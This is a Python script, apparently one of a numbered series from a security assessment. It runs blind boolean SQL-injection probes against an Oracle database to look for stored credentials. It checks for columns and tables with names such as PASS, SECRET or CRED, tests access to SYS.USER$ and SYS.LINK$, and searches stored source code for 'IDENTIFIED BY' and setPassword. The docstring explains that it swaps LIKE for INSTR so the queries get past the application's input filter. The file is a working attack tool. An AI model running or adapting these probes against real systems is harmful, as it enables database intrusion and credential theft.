"""Поиск учётных данных в словаре и исходниках (F-14), без LIKE.

Прежний перебор (cred_probe3) искал колонки и таблицы через
`COLUMN_NAME LIKE '%PASSW%'`. Символ `%` фильтр приложения режет, поэтому
такие запросы отбрасывались на входе и выглядели как «совпадений нет» —
вывод был ложным. Здесь вместо LIKE используется INSTR, который фильтр
пропускает.

Каждая проба — один бит ответа, поэтому условия короткие, а самые
селективные идут первыми.

    python3 cred_probe4.py
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'

# Слова в именах колонок: по каждому — отдельная проба (INSTR, без LIKE).
COLUMN_WORDS = [
    'PASS', 'PWD', 'SECRET', 'CRED', 'LOGIN', 'JDBC', 'CONN', 'DSN',
    'URL', 'HOST', 'PORT', 'SERVICE', 'ACCOUNT', 'DATASOURCE', 'PROP',
]

TABLE_WORDS = [
    'CONFIG', 'SETTING', 'PARAM', 'OPTION', 'CONNECT', 'CREDENTIAL',
    'PASSWORD', 'ACCOUNT', 'RESOURCE', 'PROPERT', 'SOURCE', 'AUTH',
]

OBJECT_WORDS = ['JDBC', 'AUTH', 'LOGIN', 'CONNECT', 'SECURE', 'SESSION']

# Точечные пробы: доступ к базовым таблицам SYS и следы в исходниках.
POINT_PROBES = [
    ('SYS.USER$ доступна', "EXISTS(SELECT 1 FROM SYS.USER$ WHERE ROWNUM=1)"),
    ('USER$ доступна', "EXISTS(SELECT 1 FROM USER$ WHERE ROWNUM=1)"),
    ('SYS.DBSNMP$ доступна', "EXISTS(SELECT 1 FROM SYS.DBSNMP$ WHERE ROWNUM=1)"),
    ('SYS.LINK$ доступна', "EXISTS(SELECT 1 FROM SYS.LINK$ WHERE ROWNUM=1)"),
    ('SYS.USERHISTORY$ доступна',
     "EXISTS(SELECT 1 FROM SYS.USERHISTORY$ WHERE ROWNUM=1)"),
    ('источники: IDENTIFIED BY',
     "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'IDENTIFIED BY')!=0)"),
    ('источники: getConnection',
     "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'getConnection')!=0)"),
    ('источники: setPassword',
     "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'setPassword')!=0)"),
    ('источники: PRIVATE_JDBC_WRAPPER',
     "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'PRIVATE_JDBC')!=0)"),
    ('объект PRIVATE_JDBC_WRAPPER',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE OBJECT_NAME='PRIVATE_JDBC_WRAPPER')"),
    ('объект: имя начинается с PRIVATE',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE INSTR(OBJECT_NAME,'PRIVATE')=1)"),
    ('схемы: всего',
     "(SELECT COUNT(*) FROM ALL_USERS) BETWEEN 1 AND 99"),
]


def probe_cond(name, cond):
    try:
        value = truth(cond, anchored=True)
    except Exception as exc:  # noqa: BLE001
        value = 'ошибка: %s' % str(exc)[:60]
    print('  %-44s -> %s' % (name, value), flush=True)
    return name, value


def main():
    out = {}
    jobs = []
    for word in COLUMN_WORDS:
        cond = ("EXISTS(SELECT 1 FROM ALL_TAB_COLUMNS WHERE "
                "INSTR(COLUMN_NAME,'%s')!=0)" % word)
        jobs.append(('колонки: %s' % word, cond))
    for word in TABLE_WORDS:
        cond = ("EXISTS(SELECT 1 FROM ALL_TABLES WHERE "
                "INSTR(TABLE_NAME,'%s')!=0)" % word)
        jobs.append(('таблицы: %s' % word, cond))
    for word in OBJECT_WORDS:
        cond = ("EXISTS(SELECT 1 FROM ALL_OBJECTS WHERE "
                "INSTR(OBJECT_NAME,'%s')!=0)" % word)
        jobs.append(('объекты: %s' % word, cond))
    jobs.extend(POINT_PROBES)

    with ThreadPoolExecutor(max_workers=4) as pool:
        for name, value in pool.map(lambda j: probe_cond(*j), jobs):
            out[name] = value

    path = os.path.join(DATA, 'cred_probe4.json')
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
